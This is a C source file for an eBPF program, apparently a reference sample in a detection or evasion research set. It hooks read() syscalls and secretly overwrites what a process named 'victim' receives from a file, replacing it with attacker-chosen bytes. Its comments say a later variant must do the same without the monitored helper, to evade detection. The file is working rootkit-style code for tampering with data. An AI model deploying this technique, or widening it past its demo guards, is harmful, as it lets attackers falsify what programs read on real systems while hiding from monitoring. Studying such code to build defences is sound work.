// falsify.bpf.c — REFERENCE "falsify a file read" program (Pair A original).
//
// Effect: when a process named "victim" read()s a file whose contents begin with
// the known marker "REAL", the bytes it receives are replaced with attacker-chosen
// content — using the flagged helper bpf_probe_write_user. This is the behavior an
// evasion variant must later reproduce WITHOUT that helper.
//
// Safety / blast radius: the overwrite only fires when
//   (a) the current task's comm == "victim", AND
//   (b) the buffer actually starts with the "REAL" marker.
// So it touches exactly the demo victim reading the demo file, nothing else.
//
// No vmlinux.h / BTF needed: the two syscall tracepoint contexts are declared
// inline with their stable ABI layout.

#include <linux/bpf.h>
#include <bpf/bpf_helpers.h>

char LICENSE[] SEC("license") = "GPL";

// ---- stable tracepoint ABI layouts (syscalls/sys_enter_*, sys_exit_*) --------
struct sys_enter_read_ctx {
    unsigned long long _pad;   // struct trace_entry (8 bytes)
    long               id;     // syscall nr
    unsigned long      args[6]; // args[0]=fd, args[1]=buf, args[2]=count
};
struct sys_exit_read_ctx {
    unsigned long long _pad;
    long               id;
    long               ret;    // bytes read
};

// pid_tgid -> user buffer pointer captured at read() entry
struct {
    __uint(type, BPF_MAP_TYPE_HASH);
    __uint(max_entries, 1024);
    __type(key, __u64);
    __type(value, __u64);
} inflight SEC(".maps");

static const char FAKE[] = "FAKE-INJECTED-BY-EBPF";
#define MARKER_LEN 4   // compare first 4 bytes against "REAL"

static __always_inline int is_victim(void)
{
    char comm[16] = {};
    bpf_get_current_comm(&comm, sizeof(comm));
    // comm == "victim"
    return comm[0]=='v' && comm[1]=='i' && comm[2]=='c' &&
           comm[3]=='t' && comm[4]=='i' && comm[5]=='m' && comm[6]=='\0';
}

SEC("tracepoint/syscalls/sys_enter_read")
int on_enter_read(struct sys_enter_read_ctx *ctx)
{
    if (!is_victim())
        return 0;
    __u64 key = bpf_get_current_pid_tgid();
    __u64 buf = (__u64)ctx->args[1];
    bpf_map_update_elem(&inflight, &key, &buf, BPF_ANY);
    return 0;
}

SEC("tracepoint/syscalls/sys_exit_read")
int on_exit_read(struct sys_exit_read_ctx *ctx)
{
    __u64 key = bpf_get_current_pid_tgid();
    __u64 *bufp = bpf_map_lookup_elem(&inflight, &key);
    if (!bufp)
        return 0;
    void *buf = (void *)*bufp;
    bpf_map_delete_elem(&inflight, &key);

    long ret = ctx->ret;
    if (ret <= 0)
        return 0;

    // Only overwrite a buffer that really holds the known "REAL..." content.
    char marker[MARKER_LEN] = {};
    if (bpf_probe_read_user(&marker, sizeof(marker), buf) != 0)
        return 0;
    if (!(marker[0]=='R' && marker[1]=='E' && marker[2]=='A' && marker[3]=='L'))
        return 0;

    // Clamp the write to the smaller of (bytes read, fake length).
    __u64 n = sizeof(FAKE);            // includes trailing NUL
    if ((__u64)ret < n)
        n = (__u64)ret;
    bpf_probe_write_user(buf, (void *)FAKE, n);
    return 0;
}
